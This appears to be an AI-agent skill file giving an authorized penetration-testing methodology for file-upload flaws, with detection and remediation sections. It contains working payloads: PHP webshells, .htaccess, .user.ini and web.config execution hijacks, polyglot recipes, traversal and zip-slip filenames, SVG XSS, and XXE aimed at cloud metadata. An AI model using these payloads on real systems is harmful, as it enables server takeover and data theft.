---
name: godmode-file-upload
description: "File upload attacks for authorized web and API testing: bypassing extension allow/deny lists, Content-Type and magic-byte validation, and size/dimension checks to achieve webshell execution, stored XSS, SSRF, and RCE. Covers double/null/trailing-char extensions, case and alternate PHP/ASP/JSP extensions, .htaccess/web.config server-config upload, polyglots (GIF/JPEG/PDF + code), path traversal via filename, zip-slip / symlink archive extraction, SVG XSS/XXE/SSRF, image-parser RCE (ImageMagick/ImageTragick class, Ghostscript), and content-type sniffing abuse. Includes a copy-paste Payload Arsenal (arsenal.md) and a Bypass Playbook matrix (bypasses.md). Load when testing any upload, import, avatar/attachment, or document-processing feature, or triaging CWE-434."
version: "1.2.0"
last_verified: "2026-12-25"
category: web
surface: "Web application / API"
severity: critical
difficulty: intermediate
triggers:
  - "file upload vulnerability"
  - "unrestricted file upload"
  - "webshell upload"
  - "extension bypass"
  - "magic byte bypass"
  - "zip slip"
  - "svg xss upload"
  - "imagetragick"
  - "polyglot file"
  - "cwe-434"
tags:
  - file-upload
  - web
  - rce
  - owasp-top-10
  - webshell
mitre:
  - T1190
  - T1505.003
cwe:
  - CWE-434
  - CWE-22
owasp:
  - "A05:2021"
  - "A02:2025"
  - "WSTG-BUSL-09"
capec:
  - CAPEC-17
tools:
  - burp-suite
  - fuxploider
  - upload-bypass
  - exiftool
  - evilarc
  - weevely
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-deserialization
  - godmode-access-control
  - godmode-idor
  - godmode-rce
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — File upload vulnerabilities"
    url: "https://portswigger.net/web-security/file-upload"
    kind: docs
  - title: "OWASP WSTG — Testing Upload of Malicious Files (WSTG-BUSL-09)"
    url: "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/10-Business_Logic_Testing/09-Test_Upload_of_Malicious_Files"
    kind: standard
  - title: "OWASP Cheat Sheet — File Upload"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html"
    kind: standard
  - title: "PayloadsAllTheThings — Upload Insecure Files"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files"
    kind: research
  - title: "Snyk — Zip Slip vulnerability"
    url: "https://security.snyk.io/research/zip-slip-vulnerability"
    date: "2018-06"
    kind: research
  - title: "NVD — CVE-2025-31324 (SAP NetWeaver Visual Composer unrestricted file upload RCE)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-31324"
    date: "2025-04"
    kind: cve
  - title: "CVE record — CVE-2025-53101 (ImageMagick < 7.1.2-0 / 6.9.13-26, mogrify %d filename template)"
    url: "https://www.cve.org/CVERecord?id=CVE-2025-53101"
    date: "2025-07-14"
    kind: cve
  - title: "CVE record — CVE-2026-44974 (@hapi/content duplicate Content-Disposition parameters)"
    url: "https://www.cve.org/CVERecord?id=CVE-2026-44974"
    date: "2026-07-17"
    kind: cve
  - title: "EICAR — anti-malware test file"
    url: "https://www.eicar.org/download-anti-malware-testfile/"
    date: "2026-12"
    kind: docs
  - title: "JFrog — CVE-2025-53101 ImageMagick mogrify filename-template stack overflow analysis"
    url: "https://research.jfrog.com/post/image-magick-cve-2025-53101/"
    date: "2025-07"
    kind: research
  - title: "ImageTragick — ImageMagick CVE-2016-3714 and friends"
    url: "https://imagetragick.com/"
    date: "2016-05"
    kind: advisory
  - title: "HackTricks — File Upload"
    url: "https://book.hacktricks.xyz/pentesting-web/file-upload"
    kind: research
  - title: "NVD — CVE-2025-25015 (Kibana prototype pollution via crafted file upload → code execution, CVSS 9.9)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-25015"
    date: "2025-03"
    kind: cve
  - title: "Elastic Security Advisories (ESA) — canonical Kibana/Elastic advisory index"
    url: "https://discuss.elastic.co/c/announcements/security-announcements"
    kind: advisory
  - title: "OWASP Community — Unrestricted File Upload"
    url: "https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload"
    kind: standard
---

# File Upload Attacks — Offensive Testing Methodology

An upload feature hands the attacker a write primitive into the target's storage. The impact ceiling depends on two things: **where** the file lands (is it under the webroot, served from a code-executing path?) and **how** it is validated. Get a server-executable file into an executable location and you have RCE; land active content (SVG/HTML) in a served path and you have stored XSS/SSRF; abuse the filename or an archive and you get path traversal or arbitrary file write. Defenders stack checks — extension lists, Content-Type, magic bytes, image re-encoding — so modern exploitation is about peeling those layers in the right order.

> **Authorization:** Dropping a webshell is RCE and persistence. Test only within written scope, upload the minimum-capability PoC (a fingerprint/`id` shell, not a full C2), remove artifacts you create, and never mass-upload or stage destructive payloads. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Characterise the feature** — what's accepted, what validation fires (client vs server), where the file is stored, and whether that path executes code or is served raw.
2. **Find the upload path** — recover the stored URL/filename (response, directory listing, predictable path, IDOR on an ID). No execution matters if you can't reach the file.
3. **Peel validation** — test extension, Content-Type, magic byte, and size checks independently to learn which layer blocks you.
4. **Pick the impact** — executable upload (RCE) > server-config upload > polyglot > active content (XSS/SSRF) > traversal/zip-slip (arbitrary write) > parser RCE.
5. **Prove safely** — a benign fingerprint shell / stored `alert` / OAST beacon; screenshot.
6. **Clean up & write up** with the exact bypass chain and remediation.

---

## Reconnaissance & Surface Mapping

```text
# Determine storage + execution context (the whole game)
- Upload a plain .txt and find where it's served:  /uploads/, /files/, CDN, signed S3 URL?
- Is the dir inside the webroot and handler-mapped?  .php under PHP-FPM, .aspx under IIS, .jsp under Tomcat
- Is the filename kept, normalised, or replaced with a random/UUID name? (predictability = reachability)
- Is there a second processor? thumbnailer, antivirus, PDF/office converter, image resizer (ImageMagick/Ghostscript), OCR
```

Map the validation by probing one layer at a time (upload `shell.php` → blocked? then `shell.php` with `Content-Type: image/png` → still blocked? then a GIF-header polyglot, etc.). Note client-side-only checks (JS) — intercept and modify in Burp; they never count.

---

## Detection & Triage

Decision tree from what gets rejected:

```text
Upload shell.php →
  ├─ rejected before request leaves browser         → client-side only; disable JS / edit in Burp, retry
  ├─ 200 but renamed .php -> .txt/.png               → extension rewrite; try double/alt/trailing-char ext
  ├─ "invalid file type" on Content-Type            → spoof Content-Type to image/png, resend
  ├─ "invalid image / not a valid file"             → magic-byte check; prepend GIF89a / use polyglot
  ├─ upload succeeds but file not executed           → wrong path/handler; try .htaccess/web.config, or land active content (SVG/HTML)
  └─ image re-encoded on upload                      → payload stripped; pivot to parser RCE or metadata/SVG, or an unprocessed type
```

Confirm execution with a harmless fingerprint, never a full shell first:

```php
<?php echo "GODMODE-POC-".php_uname(); ?>   <!-- reflects host string, proves code ran -->
```

---

## Exploitation

### Extension-filter bypass (deny-list / rewrite)

```text
# Alternate executable extensions the handler still runs
PHP:  .php .php3 .php4 .php5 .php7 .pht .phtml .phar .pgif .inc .phtm
ASP:  .asp .aspx .asa .cer .cdx .ashx .asmx .config .soap
JSP:  .jsp .jspx .jsw .jsv .jspf .war
# Case / whitespace / trailing chars (filesystem or parser quirks)
shell.pHp   shell.php.   shell.php%20   shell.php%00.png  (null byte — legacy PHP<5.3.4 / some stacks)
shell.php;.png   shell.php:.png (NTFS ADS)   shell.php....  (trailing dots on Windows)
# Double extension (server runs on the "wrong" one)
shell.php.png    shell.png.php    shell.jpg.php
# Multipart tricks — duplicate filename params / newline in filename
filename="shell.php"   vs   filename="shell.png"   (which does the parser trust?)
filename="shell.p\nhp"
Content-Disposition: form-data; name="file"; filename="safe.txt"; filename="shell.php"   # one header, two filenames:
#   @hapi/content < 6.0.2 kept the LAST filename (CVE-2026-44974); a validator using another parser may read the first
filename*=UTF-8''shell%2Ephp       # RFC 5987 form some parsers prefer over filename=
```

Method: fuzz the extension set (fuxploider / Burp Intruder) while watching which variant (a) is accepted and (b) is executed when requested. Acceptance ≠ execution — always re-request the stored file.

### Content-Type and magic-byte bypass

```http
POST /upload HTTP/1.1
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/png            <-- spoofed; server trusts the declared type

GIF89a;                            <-- magic bytes to pass content sniffing
<?php system($_GET['c']); ?>       <-- code after the header (valid GIF prefix + PHP)
```

`GIF89a;` is the easiest universal image-magic prefix because it's printable and tolerant of trailing bytes. For stricter parsers, embed code in EXIF with exiftool, or build a true polyglot.

### Server-config upload (turn a benign ext into code)

When you can't upload `.php`/`.asp` directly but can drop files in the execution directory, upload a config file that makes the server execute an extension you *can* upload:

```apache
# .htaccess (Apache) — make .gif execute as PHP, then upload shell.gif
AddType application/x-httpd-php .gif
```

```xml
<!-- web.config (IIS) — handler mapping / execute uploaded files in this dir -->
<configuration><system.webServer><handlers>
  <add name="x" path="*.gif" verb="*" modules="FastCgiModule"
       scriptProcessor="C:\php\php-cgi.exe" resourceType="Unspecified"/>
</handlers></system.webServer></configuration>
```

This is one of the highest-value bypasses: it defeats extension allow-lists entirely by changing how the server interprets allowed files.

### Polyglots

```bash
# JPEG/PHP polyglot via comment segment; valid image + executable code
exiftool -Comment='<?php system($_GET["c"]); ?>' legit.jpg -o shell.jpg && mv shell.jpg shell.php
# PDF/JS, GIF/JS polyglots for stored XSS where content is served with a sniffable type
```

Polyglots matter when the app validates "is this a real image?" but later serves/executes it in a context that runs the embedded code (or sniffs it as HTML/JS).

### Path traversal via filename

```text
filename="../../../../var/www/html/shell.php"    # write outside the intended dir
filename="..%2f..%2fshell.php"                    # URL-encoded
filename="....//....//shell.php"                  # nested-traversal to survive naive ../ stripping
```

Even a tightly-validated *content* check is moot if the filename controls the write location — you may land the file in the webroot or overwrite a config.

### Archive extraction: zip-slip & symlinks

```bash
# Zip Slip — traversal path inside the archive escapes the extraction dir on unzip
evilarc shell.php -o unix -d 10 -p var/www/html/   # builds ../../../../ entries
# or craft manually: entry name "../../../../var/www/html/shell.php"
# Symlink in archive — extract a symlink pointing at a sensitive file, then read it back
ln -s /etc/passwd link && zip --symlinks out.zip link
```

Applies to any feature that accepts and extracts zip/tar/jar (plugin/theme import, backup restore, "upload a folder"). Snyk's Zip Slip research catalogs affected libraries.

### SVG — XSS / XXE / SSRF

```xml
<!-- Stored XSS when the SVG is served inline (not as attachment) -->
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>
<!-- XXE / SSRF if the SVG is parsed server-side (rasterizer, metadata) -->
<?xml version="1.0"?><!DOCTYPE s [<!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<svg><text>&x;</text></svg>
```

SVG is frequently allow-listed as "an image" yet is XML + script — a reliable stored-XSS and SSRF vector against avatars and document uploads.

### Image-parser RCE (ImageTragick class, Ghostscript)

When a server-side processor (ImageMagick, GraphicsMagick, Ghostscript, libvips) handles the upload, a crafted file can reach command execution or file read in the *parser*, independent of extension checks:

```text
# ImageTragick (CVE-2016-3714) — MVG/MSL delegate command injection via crafted image
# CVE-2025-53101 is NOT upload-triggered: it is a stack overflow when an attacker controls the output filename
# template of `magick mogrify` (consecutive %d specifiers). Relevant only if your input reaches that template.
# Ghostscript -dSAFER bypasses — PostScript/EPS embedded in PDF/image pipelines
```

Fingerprint the processor (upload a file that forces a descriptive error, check response headers / conversion artifacts), then match a current CVE for that exact version — don't assume.

---

## Payload Arsenal

Curated high-signal set below; the **exhaustive, copy-paste arsenal** — the full extension matrix per handler, every magic-byte prefix, polyglot recipes, `.htaccess`/`.user.ini`/`web.config` variants, SVG XSS/XXE/SSRF bodies, archive (zip-slip/symlink/tar/zip-bomb) builders, and image-parser trigger files — is in [`arsenal.md`](arsenal.md). Load it when you need the full set for a specific stack.

### Fastest-win extension set (re-request every accepted file to confirm execution)

```text
PHP (Apache/FPM):  .php .php5 .php7 .phtml .pht .phar .phps .pgif  (also .php.png / shell.php.)
PHP (.user.ini):   upload ".user.ini" with  auto_prepend_file=shell.gif  -> runs code in that dir
ASP/IIS:           .asp .aspx .asax .ashx .asmx .cer .cshtml .config  (shell.asp;.jpg legacy)
JSP/Tomcat:        .jsp .jspx .jspf .jsw .jsv .war
Node/misc:         .svg .html .xhtml .xml  (stored-XSS/active content when served inline)
```

### Magic-byte + polyglot prefixes (append code after a valid header)

```text
GIF:  GIF89a;            JPEG: \xFF\xD8\xFF\xE0        PNG: \x89PNG\r\n\x1a\n
PDF:  %PDF-1.5           ZIP/JAR/DOCX: PK\x03\x04      BMP: BM
```

```php
GIF89a;
<?php system($_GET['c']); ?>          // valid GIF header + PHP body, passes getimagesize()-style sniff
```

### Minimal, safe fingerprint shells (prove code ran — nothing more)

```php
<?= "GODMODE-POC-".php_uname(); ?>              <!-- PHP short-echo, host string -->
```
```asp
<% Response.Write("GODMODE-POC-"&Request.ServerVariables("SERVER_NAME")) %>  ' classic ASP
```
```jsp
<%= "GODMODE-POC-"+System.getProperty("os.name") %>                          <%-- JSP --%>
```

### Server-config upload (defeat an extension allow-list by changing interpretation)

```apache
# .htaccess — make an allow-listed ext execute as PHP, then upload shell.gif
AddType application/x-httpd-php .gif
# .user.ini (PHP-FPM, no .htaccess needed) — prepend a benign uploaded .gif as PHP
auto_prepend_file=shell.gif
```

### SVG active-content one-liners

```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>              <!-- stored XSS -->
<svg xmlns="http://www.w3.org/2000/svg"><image href="x" onerror="alert(document.domain)"/></svg>
```

Each payload's *why* and the full per-engine tables live in [`arsenal.md`](arsenal.md).

---

## Current Techniques & Recent CVEs

Verify every CVE against NVD / the vendor advisory before citing it.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2025-04 | **CVE-2025-31324** — unauthenticated unrestricted file upload → webshell/RCE in SAP NetWeaver Visual Composer Metadata Uploader (`/developmentserver/metadatauploader`) | SAP NetWeaver VCFRAMEWORK 7.50 | CVSS 10.0, actively exploited, in CISA KEV — NVD; the textbook CWE-434 |
| 2025-07 | **CVE-2025-53101** — ImageMagick `magick mogrify`: consecutive `%d` specifiers in a filename template cause pointer arithmetic below the stack buffer, overflow via `vsnprintf()` (CVSS 7.4) | ImageMagick < 7.1.2-0 / 6.9.13-26 | Needs control of the mogrify output filename template, not just an uploaded image; impact per the record is memory corruption, code execution not demonstrated there — CVE record, JFrog |
| 2025-03 | **CVE-2025-25015** — Kibana prototype pollution reachable **via a crafted file upload** + specially crafted HTTP requests → code execution; exploitable by the low-priv Viewer role | Kibana 8.15.0–<8.17.1 (fixed 8.17.3 line) | NVD, CVSS 9.9 — upload is the injection vector; cross-ref `godmode-prototype-pollution` |
| 2025 | **Arbitrary file upload → RCE in app upload endpoints** — recurring CWE-434 class in 2025 advisories (e.g. CMS/document-management upload handlers writing to web-served dirs with no real validation) | various web apps / plugins | Verify the exact CVE + version against the vendor advisory/NVD before reporting; pattern, not a single product |
| 2016-05 | **ImageTragick (CVE-2016-3714)** — MVG/MSL delegate command injection; still found where ImageMagick policy.xml is permissive | ImageMagick image pipelines | imagetragick.com — check `policy.xml` hardening |
| 2018-06 | **Zip Slip** — archive-entry path traversal on extraction; broad set of affected libraries across languages | any zip/tar/jar extractor | Snyk research — still recurs in import/restore features |
| ongoing | **`.user.ini` upload** (PHP-FPM) — drop a `.user.ini` with `auto_prepend_file` to run an allow-listed `.gif`/`.jpg` as PHP without needing `.htaccess` | PHP-FPM / CGI upload dirs | PayloadsAllTheThings / HackTricks — defeats `.htaccess`-disabled hardening |
| ongoing | **Server-config upload** (.htaccess / web.config) to execute allow-listed extensions | Apache / IIS upload dirs | OWASP / community writeups — defeats extension allow-lists |

---

## Bypass Playbook

Each row ties a trick to the **control it defeats** and the **observable** it leaves. Peel one control at a time — a single combined payload tells you nothing when it fails. The full matrix (every extension/content-type/magic-byte permutation, parser-confusion cases, and the exact order to try them) is in [`bypasses.md`](bypasses.md).

| Control in the way | Bypass | Leaves in logs |
|---|---|---|
| Client-side JS check | Intercept in Burp / disable JS; the request never had to obey the UI | nothing client-side; normal POST |
| `Content-Type` allow-list | Spoof to `image/png`/`image/jpeg`/`application/octet-stream`; send **two** `Content-Type` headers | CT vs extension mismatch |
| Magic-byte / `getimagesize()` sniff | Prepend `GIF89a;` / `\xFF\xD8\xFF` / `%PDF`, put code after the header (polyglot) | image magic followed by `<?php`/`<%`/`<script` |
| Extension deny-list | Alt handler ext (`.phtml`,`.phar`,`.cer`,`.jspx`), mixed case `.pHp`, trailing `.`/space/`%00`, double ext, NTFS ADS `:.png` | executable ext in upload dir |
| Extension allow-list | `.htaccess`/`.user.ini`/`web.config` server-config upload (change interpretation of an allowed ext) | config file in upload dir |
| Image re-encoding | Pivot to parser RCE (ImageMagick/Ghostscript), SVG active content, or a non-re-encoded type (PDF/archive) | delegate/convert commands; SVG with script |
| Size / dimension cap | Keep a valid small image header so the check passes, append code after | small valid image + trailing bytes |
| Filename-based path control | `../`/`..%2f`/`....//` traversal, absolute path, overlong name; duplicate `filename=` params; newline in filename | writes outside the intended dir |
| Upload content scanner (AV/YARA) | Test whether it inspects at all: upload the EICAR test string as `.txt`, inside a zip, and inside a nested or password-protected zip; report which variants are stored unscanned. No malware or evasion | EICAR hits (or none) in scanner logs |

```text
# Order of attack when you don't know which layer blocks you:
shell.php  →  Content-Type:image/png  →  GIF89a; prefix  →  .phtml/.phar  →  .pHp / trailing dot
           →  .htaccess / .user.ini   →  SVG onload      →  traversal filename  →  parser RCE
```

Cross-surface WAF evasion (encoding, chunked bodies, HTTP desync to slip the body past the front-end) lives in `godmode-waf-bypass`.

---

## Proving Impact (Safe PoC)

- **RCE:** upload a minimal fingerprint shell that only echoes `php_uname()`/`id`, request it once, screenshot the host string. Do not install a full webshell/C2 or run destructive commands. Remove the file afterward.
- **Stored XSS (SVG/HTML):** benign `alert(document.domain)` served in the victim context; screenshot. No session theft against real users.
- **SSRF/XXE (SVG):** OAST callback or a single non-sensitive metadata read (prove the fetch, don't dump credentials).
- **Traversal/zip-slip:** write a uniquely-named benign canary file to a location you shouldn't reach, then show it; don't overwrite real files.
- Log every artifact you create (path + name) so cleanup is complete.

## Detection / Defender View

- **In logs:** uploads with executable extensions or double extensions; requests to uploaded files under `/uploads/` returning dynamic content; `.htaccess`/`web.config` appearing in upload dirs; GIF/JPEG magic bytes followed by `<?php`/`<%`/`<script>`; archive extraction creating files outside the target dir; ImageMagick/Ghostscript delegate commands in process logs.
- **Signatures/queries:** YARA/AV on uploaded content (webshell signatures); WAF rules on upload Content-Type vs extension mismatch; EDR on web-server user writing then executing a new file; file-integrity monitoring on webroot and upload dirs; alert on new `.php/.aspx/.jsp` in upload paths.
- **Hunt:** webshell indicators (`system(`, `eval(`, `passthru(`, base64 blobs) in uploaded files; outbound connections from the web user; unexpected handler mappings; symlinks created by extraction.

## Remediation

- **Store uploads outside the webroot** (or in object storage) and serve them via a handler that never executes them; set `Content-Disposition: attachment` and a correct, non-sniffable `Content-Type` with `X-Content-Type-Options: nosniff`.
- **Generate server-side filenames** (random/UUID) with a validated extension; never trust the client filename or path.
- **Validate by allow-list** of extensions *and* verify real content type (magic bytes / library parse), and re-encode images to strip embedded payloads.
- **Disable execution in upload dirs** (`php_admin_flag engine off`, remove handler mappings, deny `.htaccess` overrides with `AllowOverride None`).
- **Harden processors:** restrictive ImageMagick `policy.xml` (disable MVG/MSL/EPHEMERAL/URL/PS/PDF delegates), Ghostscript `-dSAFER`, patch libvips/ImageMagick; run converters sandboxed.
- **Safe archive extraction:** canonicalise and verify every entry stays under the target dir (defeat zip-slip), reject symlinks and absolute/`..` paths, cap entry count/size (zip bomb).
- **SVG:** treat as active content — sanitise (remove scripts/handlers) or never serve inline; disable external entities in any server-side XML parse.

## Engagement Cheatsheet

```bash
# 1. baseline: upload benign.txt, find served URL + execution context
# 2. extension peel:  shell.php -> .pHp -> .php.png -> .phtml -> fuzz (fuxploider)
# 3. content peel:    Content-Type: image/png  +  GIF89a; prefix  +  <?php fingerprint ?>
# 4. if dir is writable but not executing:  .htaccess (AddType ... .gif) / web.config
# 5. active content:  svg onload=alert(document.domain)   |  archive: evilarc zip-slip
# 6. processor RCE:   fingerprint ImageMagick/Ghostscript -> match current CVE
# 7. request stored file, confirm POC, screenshot, delete artifact, write up
```

## Pitfalls & OPSEC

- **Acceptance ≠ execution.** The server may accept `shell.php` and store it harmlessly; always re-request it to confirm it runs.
- **Reachability first.** Random/UUID filenames or storage outside the webroot can make a dropped shell unreachable — recover the real path before celebrating.
- **Null-byte and some legacy tricks are dead** on modern stacks — try them, but don't rely on them.
- **Re-encoding kills embedded payloads** — if the app resizes/re-saves images, pivot to parser RCE, SVG, or a non-image type rather than fighting it.
- **Webshells are loud and persistent** — AV/EDR flag them; keep PoCs minimal, uniquely named, and delete them. Note their SHA/path in the report.
- **Zip bombs / huge files can DoS** the processor — size-cap your test archives; don't stress production.
- **SVG inline vs attachment** decides XSS — if it downloads instead of rendering, it won't execute; confirm the serving behavior.

## Key References

- CWE-434 (Unrestricted Upload of File with Dangerous Type), CWE-22 (Path Traversal); OWASP A05:2021 / A02:2025; WSTG-BUSL-09; CAPEC-17; ATT&CK T1190, T1505.003.
- PortSwigger Web Security Academy — File upload vulnerabilities — https://portswigger.net/web-security/file-upload
- CVE-2026-44974 (@hapi/content duplicate filename) — https://www.cve.org/CVERecord?id=CVE-2026-44974 ; EICAR test file — https://www.eicar.org/download-anti-malware-testfile/
- OWASP WSTG — Upload of Malicious Files — https://owasp.org/www-project-web-security-testing-guide/ ; OWASP File Upload Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html
- PayloadsAllTheThings — Upload Insecure Files — https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files
- Snyk — Zip Slip — https://security.snyk.io/research/zip-slip-vulnerability
- CVE-2025-31324 (SAP NetWeaver) — https://nvd.nist.gov/vuln/detail/CVE-2025-31324 ; CVE-2025-53101 (ImageMagick mogrify filename-template overflow, not upload-triggered) — https://research.jfrog.com/post/image-magick-cve-2025-53101/ ; CVE-2025-25015 (Kibana PP via file upload) — https://nvd.nist.gov/vuln/detail/CVE-2025-25015 ; ImageTragick — https://imagetragick.com/
- Companion files in this skill folder: [`arsenal.md`](arsenal.md) (full payload set), [`bypasses.md`](bypasses.md) (full bypass matrix).
- HackTricks — File Upload — https://book.hacktricks.xyz/pentesting-web/file-upload
